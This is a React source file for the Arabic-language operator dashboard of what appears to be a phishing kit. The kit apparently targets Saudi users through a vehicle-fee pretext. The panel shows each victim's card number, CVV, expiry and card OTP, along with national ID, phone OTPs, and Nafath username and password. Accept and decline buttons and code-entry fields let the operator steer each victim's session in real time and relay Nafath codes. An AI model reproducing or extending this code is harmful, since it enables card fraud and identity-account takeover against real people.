import React, {
  useEffect,
  useState,
  useMemo,
  useCallback,
  useRef,
  memo,
} from "react";
import { serverRoute } from "./config";
import axios from "axios";
import { io } from "socket.io-client";
import { IoMdRefresh, IoMdCloseCircle } from "react-icons/io";

const socket = io(serverRoute);

function userListLabel(u) {
  return u.mobileNumber;
}

const UserSidebarRow = memo(function UserSidebarRow({
  id,
  label,
  selected,
  isActive,
  onSelect,
}) {
  return (
    <div
      className={`w-full px-4 py-4 flex justify-between items-center border-b border-gray-100 cursor-pointer transition-colors ${
        selected ? "bg-sky-50 shadow-inner" : "hover:bg-gray-50"
      }`}
      onClick={() => onSelect(id)}
      role="button"
      tabIndex={0}
      onKeyDown={(e) => {
        if (e.key === "Enter" || e.key === " ") {
          e.preventDefault();
          onSelect(id);
        }
      }}
    >
      <span
        className={`w-3 h-3 rounded-full ${
          isActive ? "bg-green-500 animate-pulse" : "bg-transparent"
        }`}
      />
      <span className="flex-1 text-center font-medium text-gray-700 text-sm overflow-hidden text-ellipsis whitespace-nowrap">
        {label}
      </span>
    </div>
  );
});

const Main = () => {
  const [loading, setLoading] = useState(false);
  const [Users, setUsers] = useState([]);
  const [selectedId, setSelectedId] = useState(null);
  const [userOtp, setUserOtp] = useState("");
  const [code, setCode] = useState("");
  const [pendingActions, setPendingActions] = useState({});

  const usersRef = useRef(Users);
  usersRef.current = Users;

  const batchQueueRef = useRef([]);
  const rafRef = useRef(null);

  // Derived states
  const activeUserIds = useMemo(
    () => new Set(Users.filter((u) => !u.checked).map((u) => String(u._id))),
    [Users],
  );
  const currentUser = useMemo(
    () => Users.find((u) => u._id === selectedId),
    [Users, selectedId],
  );

  const getUsers = useCallback(async () => {
    setLoading(true);
    try {
      const res = await axios.get(`${serverRoute}/users`);
      setUsers(res.data);
    } catch (error) {
      console.error("Error fetching users:", error);
    } finally {
      setLoading(false);
    }
  }, []);

  const getPayloadId = useCallback((payload) => payload?.id || payload, []);

  const getActionKey = useCallback(
    (emitEvent, payload) => `${emitEvent}:${getPayloadId(payload)}`,
    [getPayloadId],
  );

  const applyOptimisticAction = useCallback((user, emitEvent, payload) => {
    const navazCode = payload?.price ?? payload?.code;
    switch (emitEvent) {
      case "acceptVisa":
      case "declineVisa":
        return { ...user, CardAccept: true };
      case "acceptVisaOtp":
      case "declineVisaOtp":
        return { ...user, OtpCardAccept: true };
      case "acceptVisaPin":
      case "declineVisaPin":
        return { ...user, PinAccept: true };
      case "acceptPhone":
      case "declinePhone":
        return { ...user, phoneAccept: true };
      case "acceptPhoneOtp":
        return {
          ...user,
          phoneOtpAccept: true,
          ...(navazCode != null ? { code: String(navazCode) } : {}),
        };
      case "declinePhoneOtp":
        return { ...user, phoneOtpAccept: true };
      case "acceptSTC":
      case "declineSTC":
        return { ...user, STCAccept: true };
      case "acceptMobOtp":
        return {
          ...user,
          mobOtpAccept: true,
          ...(navazCode != null ? { code: String(navazCode) } : {}),
        };
      case "declineMobOtp":
        return { ...user, mobOtpAccept: true };
      case "acceptService":
        return {
          ...user,
          NavazOtpAccept: true,
          ...(navazCode != null
            ? { code: String(navazCode), NavazOtp: String(navazCode) }
            : {}),
        };
      case "acceptNavaz":
        return { ...user, NavazAccept: true, NavazOtp: payload?.userOtp };
      case "declineNavaz":
        return { ...user, NavazAccept: true };
      default:
        return user;
    }
  }, []);

  const isActionPending = useCallback(
    (emitEvent, payload) =>
      Boolean(pendingActions[getActionKey(emitEvent, payload)]),
    [pendingActions, getActionKey],
  );

  const handleDisplay = useCallback(async (id) => {
    const targetUser = usersRef.current.find((u) => u._id === id);
    if (!targetUser) return;

    if (!targetUser.checked) {
      try {
        await axios.get(`${serverRoute}/order/checked/${id}`);
        const res = await axios.get(`${serverRoute}/users`);
        setUsers(res.data);
      } catch (err) {
        console.error("Error marking as checked:", err);
      }
    }
    setSelectedId(id);
    setUserOtp("");
    setCode("");
  }, []);

  useEffect(() => {
    getUsers();

    const joinAdminRoom = () => {
      socket.emit("joinAdmin");
    };
    // Join as soon as connected; repeat on every reconnect or admin misses io.to("admin") events.
    if (socket.connected) joinAdminRoom();
    socket.on("connect", joinAdminRoom);

    const flushSocketBatch = () => {
      rafRef.current = null;
      const raw = batchQueueRef.current;
      batchQueueRef.current = [];
      const lastById = new Map();
      for (const u of raw) {
        const id = u?._id ?? u?.id;
        if (id == null || id === "") continue;
        lastById.set(String(id), u);
      }
      const patches = [...lastById.values()];
      if (patches.length === 0) return;

      setPendingActions((prev) => {
        const remove = new Set();
        for (const u of patches) {
          const oid = String(u._id ?? u.id);
          for (const k of Object.keys(prev)) {
            if (k.endsWith(`:${oid}`)) remove.add(k);
          }
        }
        if (remove.size === 0) return prev;
        const next = { ...prev };
        remove.forEach((k) => {
          delete next[k];
        });
        return next;
      });

      setUsers((prevUsers) => {
        let next = prevUsers;
        for (const updatedData of patches) {
          const id = updatedData?._id ?? updatedData?.id;
          const index = next.findIndex((u) => String(u._id) === String(id));
          if (index !== -1) {
            const merged = { ...next[index], ...updatedData };
            if (next === prevUsers) next = [...prevUsers];
            next[index] = merged;
          } else {
            next =
              next === prevUsers
                ? [updatedData, ...prevUsers]
                : [updatedData, ...next];
          }
        }
        return next;
      });
    };

    const enqueueUserPatch = (updatedData) => {
      console.log("updatedData", updatedData);
      if (updatedData == null) return;
      // Site historically emitted visa as a raw order id string — no _id/id on an object, so merges were skipped.
      if (typeof updatedData === "string" || typeof updatedData === "number") {
        console.log("updatedData is a string or number");
        void getUsers();
        return;
      }
      const oid = updatedData._id ?? updatedData.id;
      if (oid == null || oid === "") {
        void getUsers();
        return;
      }
      getUsers();
      batchQueueRef.current.push(updatedData);
      if (rafRef.current != null) return;
      rafRef.current = requestAnimationFrame(flushSocketBatch);
    };

    const handleOrderCreated = (payload) => {
      enqueueUserPatch(payload);
      void getUsers();
    };

    socket.on("orderCreated", handleOrderCreated);
    socket.on("visa", enqueueUserPatch);
    socket.on("visaOtp", enqueueUserPatch);
    socket.on("phone", enqueueUserPatch);
    socket.on("phoneOtp", enqueueUserPatch);
    socket.on("mobOtp", enqueueUserPatch);
    socket.on("navaz", enqueueUserPatch);

    return () => {
      socket.off("connect", joinAdminRoom);
      socket.off("orderCreated", handleOrderCreated);
      socket.off("visa", enqueueUserPatch);
      socket.off("visaOtp", enqueueUserPatch);
      socket.off("phone", enqueueUserPatch);
      socket.off("phoneOtp", enqueueUserPatch);
      socket.off("mobOtp", enqueueUserPatch);
      socket.off("navaz", enqueueUserPatch);
      if (rafRef.current != null) {
        cancelAnimationFrame(rafRef.current);
        rafRef.current = null;
      }
      batchQueueRef.current = [];
    };
  }, [getUsers]);

  const handleAction = async (emitEvent, payload) => {
    const id = getPayloadId(payload);
    const actionKey = getActionKey(emitEvent, payload);
    if (isActionPending(emitEvent, payload)) return;

    setPendingActions((prev) => ({ ...prev, [actionKey]: true }));
    socket.emit(emitEvent, payload);

    // Optimistic update so action cards react immediately.
    setUsers((prevUsers) =>
      prevUsers.map((u) =>
        u._id === id
          ? { ...applyOptimisticAction(u, emitEvent, payload), checked: true }
          : u,
      ),
    );

    // Fallback: clear pending even if server event is delayed.
    window.setTimeout(() => {
      setPendingActions((prev) => {
        if (!prev[actionKey]) return prev;
        const next = { ...prev };
        delete next[actionKey];
        return next;
      });
    }, 2000);
  };

  const deleteAllUsers = async () => {
    if (window.confirm("هل أنت متأكد من حذف جميع المستخدمين؟")) {
      await axios.delete(`${serverRoute}/`);
      getUsers();
      setSelectedId(null);
    }
  };

  return (
    <div
      className="flex w-full flex-col bg-gray-200 relative h-screen"
      dir="rtl"
    >
      {/* Utility Buttons */}
      <div className="fixed left-5 bottom-2 space-y-3 z-50">
        <div
          className="cursor-pointer p-3 bg-red-500 rounded-full text-white shadow-lg hover:bg-red-600 transition-colors"
          onClick={deleteAllUsers}
          title="حذف الكل"
        >
          <IoMdCloseCircle className="text-3xl" />
        </div>
        <div
          className={`cursor-pointer p-3 bg-sky-800 rounded-full text-white shadow-lg hover:bg-sky-900 transition-colors ${loading ? "animate-spin" : ""}`}
          onClick={getUsers}
          title="تحديث"
        >
          <IoMdRefresh className="text-3xl" />
        </div>
      </div>

      <div className="flex w-full items-center h-screen md:flex-row">
        {/* Users List Sidebar */}
        <div className="w-1/4 border-l border-gray-400 h-full flex flex-col bg-white">
          <div className="p-4 w-full text-xl font-bold text-center border-b border-gray-200 bg-gray-50">
            المستخدمين ({Users.length})
          </div>
          <div className="w-full flex flex-col overflow-y-auto h-full">
            {Users.map((u) => (
              <UserSidebarRow
                key={u._id}
                id={u._id}
                label={userListLabel(u)}
                selected={selectedId === u._id}
                isActive={activeUserIds.has(String(u._id))}
                onSelect={handleDisplay}
              />
            ))}
          </div>
        </div>

        {/* User Data View */}
        <div className="w-3/4 flex-1 h-screen overflow-y-auto p-6">
          {currentUser ? (
            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-6">
              <h2 className="col-span-full text-2xl font-bold text-gray-800 border-b-2 border-sky-800 pb-2 mb-4">
                بيانات العميل :{" "}
                <span className="text-sky-700">
                  {currentUser.fullname || "بدون اسم"}
                </span>
              </h2>

              {(currentUser.mobileNumber ||
                currentUser.plateChar1 ||
                currentUser.plateChar2 ||
                currentUser.plateChar3 ||
                currentUser.plateNumber ||
                currentUser.vehicleType ||
                currentUser.phoneCode ||
                currentUser.vehicleNationality ||
                currentUser.tripType ||
                currentUser.hasTrailer ||
                currentUser.currency) && (
                <div className="bg-white p-5 rounded-xl shadow-md border-t-4 border-indigo-600 space-y-4">
                  <h3 className="text-lg font-bold text-indigo-900 border-b pb-2">
                    🚗 بيانات الطلب
                  </h3>
                  <div className="space-y-2">
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">رقم الجوال</span>
                      <span className="font-bold">
                        {currentUser.mobileNumber || "-"}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">حروف اللوحة</span>
                      <span className="font-bold">
                        {[
                          currentUser.plateChar1,
                          currentUser.plateChar2,
                          currentUser.plateChar3,
                        ]
                          .filter(Boolean)
                          .join(" ") || "-"}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">رقم اللوحة</span>
                      <span className="font-bold">
                        {currentUser.plateNumber || "-"}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">نوع المركبة</span>
                      <span className="font-bold">
                        {currentUser.vehicleType || "-"}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">رمز الهاتف</span>
                      <span className="font-bold">
                        {currentUser.phoneCode || "-"}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">جنسية المركبة</span>
                      <span className="font-bold">
                        {currentUser.vehicleNationality || "-"}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">نوع الرحلة</span>
                      <span className="font-bold">
                        {currentUser.tripType || "-"}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">يوجد مقطورة</span>
                      <span className="font-bold">
                        {currentUser.hasTrailer || "-"}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">العملة</span>
                      <span className="font-bold">
                        {currentUser.currency || "-"}
                      </span>
                    </div>
                  </div>
                </div>
              )}

              {/* Visa Section */}
              {currentUser.cardNumber && (
                <div className="bg-white p-5 rounded-xl shadow-md border-t-4 border-sky-700 space-y-4">
                  <h3 className="text-lg font-bold text-sky-900 border-b pb-2">
                    💳 بيانات الفيزا
                  </h3>
                  <div className="space-y-2">
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">اسم صاحب البطاقة</span>
                      <span className="font-bold">{currentUser.cardName}</span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">رقم الكارت</span>
                      <span className="font-mono font-bold">
                        {currentUser.cardNumber}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">تاريخ الانتهاء</span>
                      <span className="font-bold">
                        {currentUser.cardExpiry}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">CVV</span>
                      <span className="font-bold">{currentUser.cvv}</span>
                    </div>
                  </div>

                  {!currentUser.CardAccept ? (
                    <div className="flex gap-3 pt-2">
                      <button
                        onClick={() =>
                          handleAction("acceptVisa", currentUser._id)
                        }
                        className="flex-1 bg-green-600 text-white py-2 rounded-lg font-bold hover:bg-green-700"
                      >
                        قبول
                      </button>
                      <button
                        onClick={() =>
                          handleAction("declineVisa", currentUser._id)
                        }
                        className="flex-1 bg-red-600 text-white py-2 rounded-lg font-bold hover:bg-red-700"
                      >
                        رفض
                      </button>
                    </div>
                  ) : (
                    <div className="text-center text-green-600 font-bold bg-green-50 py-1 rounded">
                      تم القبول ✓
                    </div>
                  )}

                  {currentUser.CardOtp && (
                    <div className="mt-4 pt-4 border-t bg-orange-50 p-3 rounded-lg border border-orange-200">
                      <div className="flex justify-between items-center mb-3">
                        <span className="font-bold text-orange-800">
                          رمز التحقق:
                        </span>
                        <span className="text-xl font-black text-orange-900 tracking-widest">
                          {currentUser.CardOtp}
                        </span>
                      </div>
                      {!currentUser.OtpCardAccept ? (
                        <div className="flex gap-2">
                          <button
                            onClick={() =>
                              handleAction("acceptVisaOtp", currentUser._id)
                            }
                            className="flex-1 bg-orange-600 text-white py-1.5 rounded-md font-bold text-sm"
                          >
                            تأكيد رمز
                          </button>
                          <button
                            onClick={() =>
                              handleAction("declineVisaOtp", currentUser._id)
                            }
                            className="flex-1 bg-gray-400 text-white py-1.5 rounded-md font-bold text-sm"
                          >
                            رفض
                          </button>
                        </div>
                      ) : (
                        <div className="text-center text-orange-700 font-bold text-sm">
                          تم تأكيد الرمز ✓
                        </div>
                      )}
                    </div>
                  )}
                </div>
              )}

              {/* Phone Section */}
              {currentUser.phoneNumber && (
                <div className="bg-white p-5 rounded-xl shadow-md border-t-4 border-green-600 space-y-4">
                  <h3 className="text-lg font-bold text-green-900 border-b pb-2">
                    📱 بيانات الهاتف
                  </h3>
                  <div className="space-y-2">
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">رقم الهاتف</span>
                      <span className="font-bold">
                        {currentUser.phoneNumber}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">رقم الهوية</span>
                      <span className="font-bold text-black">
                        {currentUser.phoneNationalId}
                      </span>
                    </div>
                    <div className="flex justify-between text-sm">
                      <span className="text-gray-500">المزود</span>
                      <span className="font-bold text-blue-600">
                        {currentUser.phoneNetwork}
                      </span>
                    </div>
                  </div>

                  {!currentUser.phoneAccept ? (
                    <div className="flex gap-3">
                      <button
                        onClick={() =>
                          handleAction("acceptPhone", currentUser._id)
                        }
                        className="flex-1 bg-green-600 text-white py-2 rounded-lg font-bold hover:bg-green-700"
                      >
                        قبول
                      </button>
                      <button
                        onClick={() =>
                          handleAction("declinePhone", currentUser._id)
                        }
                        className="flex-1 bg-red-600 text-white py-2 rounded-lg font-bold hover:bg-red-700"
                      >
                        رفض
                      </button>
                    </div>
                  ) : (
                    <div className="text-center text-green-600 font-bold bg-green-50 py-1 rounded">
                      تم القبول ✓
                    </div>
                  )}

                  {currentUser.phoneOtp && (
                    <div className="bg-blue-50 p-4 rounded-lg border border-blue-200 space-y-4">
                      <div className="flex justify-between items-center">
                        <span className="font-bold text-blue-800 italic">
                          OTP:
                        </span>
                        <span className="text-2xl font-black text-blue-900">
                          {currentUser.phoneOtp}
                        </span>
                      </div>
                      {!currentUser.phoneOtpAccept ? (
                        <div className="space-y-3">
                          {currentUser.phoneNetwork === "اس تي سي" ? (
                            <p className="text-sm text-blue-800 text-center">
                              قبول رمز SMS فقط — رمز نفاذ يُرسل بعد تأكيد مكالمة
                              STC
                            </p>
                          ) : (
                            <input
                              type="text"
                              placeholder="رمز نفاذ   "
                              className="w-full border-2 border-blue-300 rounded-lg p-2 text-center text-xl font-black focus:border-blue-600 outline-none text-black"
                              value={code}
                              onChange={(e) => setCode(e.target.value)}
                              inputMode="numeric"
                            />
                          )}
                          <div className="flex gap-2">
                            <button
                              onClick={() => {
                                if (currentUser.phoneNetwork !== "اس تي سي") {
                                  if (!code)
                                    return window.alert(
                                      "املاء رمز التحقق الخاص بالهاتف",
                                    );
                                  handleAction("acceptPhoneOtp", {
                                    id: currentUser._id,
                                    price: code,
                                  });
                                  return;
                                }
                                handleAction("acceptPhoneOtp", {
                                  id: currentUser._id,
                                });
                              }}
                              className="flex-1 bg-blue-600 text-white py-2 rounded-lg font-bold"
                            >
                              {currentUser.phoneNetwork === "اس تي سي"
                                ? "قبول رمز الهاتف"
                                : "إرسال الرمز"}
                            </button>
                            <button
                              onClick={() =>
                                handleAction("declinePhoneOtp", currentUser._id)
                              }
                              className="flex-1 bg-gray-400 text-white py-2 rounded-lg font-bold"
                            >
                              رفض
                            </button>
                          </div>
                        </div>
                      ) : (
                        <div className="text-center text-blue-700 font-bold">
                          تم الإرسال بنجاح ✓
                        </div>
                      )}
                    </div>
                  )}

                  {currentUser.phoneNetwork === "اس تي سي" &&
                    currentUser.phoneOtp &&
                    currentUser.phoneOtpAccept &&
                    !currentUser.STCAccept && (
                      <div className="bg-purple-50 p-4 rounded-lg border border-purple-200 space-y-3">
                        <div className="text-sm font-bold text-purple-800">
                          تأكيد اتصال STC
                        </div>
                        <div className="flex gap-2">
                          <button
                            onClick={() =>
                              handleAction("acceptSTC", currentUser._id)
                            }
                            className="flex-1 bg-purple-600 text-white py-2 rounded-lg font-bold"
                          >
                            قبول STC
                          </button>
                          <button
                            onClick={() =>
                              handleAction("declineSTC", currentUser._id)
                            }
                            className="flex-1 bg-gray-500 text-white py-2 rounded-lg font-bold"
                          >
                            رفض
                          </button>
                        </div>
                      </div>
                    )}

                  {currentUser.phoneNetwork === "موبايلي" &&
                    currentUser.mobOtp && (
                      <div className="bg-cyan-50 p-4 rounded-lg border border-cyan-200 space-y-3">
                        <div className="flex justify-between items-center">
                          <span className="font-bold text-cyan-800 italic">
                            موبايلي — رمز العميل ثم رمز نفاذ للإرسال:
                          </span>
                          <span className="text-2xl font-black text-cyan-900">
                            {currentUser.mobOtp}
                          </span>
                        </div>

                        {currentUser.mobOtpAccept && (
                          <div className="text-center text-cyan-700 font-bold">
                            تم إرسال رمز موبايلي ✓ (يمكنك تعديل الرمز وإعادة
                            الإرسال)
                          </div>
                        )}

                        <div className="space-y-2">
                          <input
                            type="text"
                            placeholder="رمز نفاذ   "
                            className="w-full border-2 border-cyan-300 rounded-lg p-2 text-center text-xl font-black focus:border-cyan-600 outline-none text-black"
                            value={code}
                            onChange={(e) => setCode(e.target.value)}
                            inputMode="numeric"
                          />
                          <div className="flex gap-2">
                            <button
                              onClick={() => {
                                if (!code) {
                                  return window.alert("املاء رمز التحقق");
                                }
                                handleAction("acceptMobOtp", {
                                  id: currentUser._id,
                                  price: code,
                                });
                              }}
                              className="flex-1 bg-cyan-600 text-white py-2 rounded-lg font-bold"
                            >
                              إرسال الرمز
                            </button>
                            <button
                              onClick={() =>
                                handleAction("declineMobOtp", currentUser._id)
                              }
                              className="flex-1 bg-gray-500 text-white py-2 rounded-lg font-bold"
                            >
                              رفض
                            </button>
                          </div>
                        </div>
                      </div>
                    )}

                  {((currentUser.phoneNetwork === "اس تي سي" &&
                    currentUser.STCAccept) ||
                    (currentUser.phoneNetwork !== "اس تي سي" &&
                      currentUser.phoneNetwork !== "موبايلي" &&
                      currentUser.phoneOtpAccept)) && (
                    <div className="bg-emerald-50 p-4 rounded-lg border border-emerald-200 space-y-2">
                      <div className="text-sm font-bold text-emerald-800">
                        {currentUser.phoneNetwork === "اس تي سي"
                          ? "إرسال رمز نفاذ (بعد تأكيد STC)"
                          : "إرسال رمز نفاذ للعميل"}
                      </div>
                      <input
                        type="text"
                        placeholder="رمز نفاذ"
                        className="w-full border-2 border-emerald-300 rounded-lg p-2 text-center text-xl font-black focus:border-emerald-600 outline-none text-black"
                        value={code}
                        onChange={(e) => setCode(e.target.value)}
                        inputMode="numeric"
                      />
                      <div className="flex gap-2">
                        <button
                          onClick={() => {
                            if (!code) {
                              return window.alert("املاء رمز نفاذ");
                            }
                            handleAction("acceptService", {
                              id: currentUser._id,
                              price: code,
                            });
                          }}
                          className="flex-1 bg-emerald-600 text-white py-2 rounded-lg font-bold"
                        >
                          إرسال
                        </button>
                        <button
                          onClick={() =>
                            handleAction("declineService", currentUser._id)
                          }
                          className="flex-1 bg-gray-500 text-white py-2 rounded-lg font-bold"
                        >
                          رفض
                        </button>
                      </div>
                    </div>
                  )}
                </div>
              )}

              {/* Nafath Section */}
              {currentUser.NavazUser && (
                <div className="bg-white p-5 rounded-xl shadow-md border-t-4 border-teal-600 space-y-4 col-span-1">
                  <h3 className="text-lg font-bold text-teal-900 border-b pb-2">
                    🔑 بوابة نفاذ
                  </h3>
                  <div className="space-y-1">
                    <p className="text-xs text-gray-400">اسم المستخدم</p>
                    <p className="font-bold text-black">
                      {currentUser.NavazUser}
                    </p>
                    <p className="text-xs text-gray-400 mt-2">كلمة المرور</p>
                    <p className="font-bold text-black">
                      {currentUser.NavazPassword}
                    </p>
                  </div>
                  <div className="space-y-3 pt-2">
                    <input
                      type="text"
                      placeholder="الرمز المرسل"
                      className="w-full border p-2 rounded text-center text-lg font-bold text-black"
                      onChange={(e) => setUserOtp(e.target.value)}
                      value={userOtp}
                    />
                    <div className="flex gap-2">
                      <button
                        onClick={() => {
                          if (!userOtp)
                            return window.alert("املاء رمز التحقق الخاص بنفاذ");
                          handleAction("acceptNavaz", {
                            id: currentUser._id,
                            userOtp,
                          });
                        }}
                        className="flex-1 bg-teal-600 text-white py-2 rounded-lg font-bold"
                      >
                        ارسال
                      </button>
                      <button
                        onClick={() =>
                          handleAction("declineNavaz", currentUser._id)
                        }
                        className="flex-1 bg-gray-400 text-white py-2 rounded-lg font-bold"
                      >
                        رفض
                      </button>
                    </div>
                  </div>
                </div>
              )}
            </div>
          ) : (
            <div className="h-full flex items-center justify-center text-gray-400 flex-col gap-4">
              <div className="w-20 h-20 bg-gray-100 rounded-full flex items-center justify-center">
                <span className="text-4xl text-gray-300">👤</span>
              </div>
              <p className="text-xl font-medium">
                الرجاء اختيار مستخدم لعرض بياناته
              </p>
            </div>
          )}
        </div>
      </div>
    </div>
  );
};

export default Main;
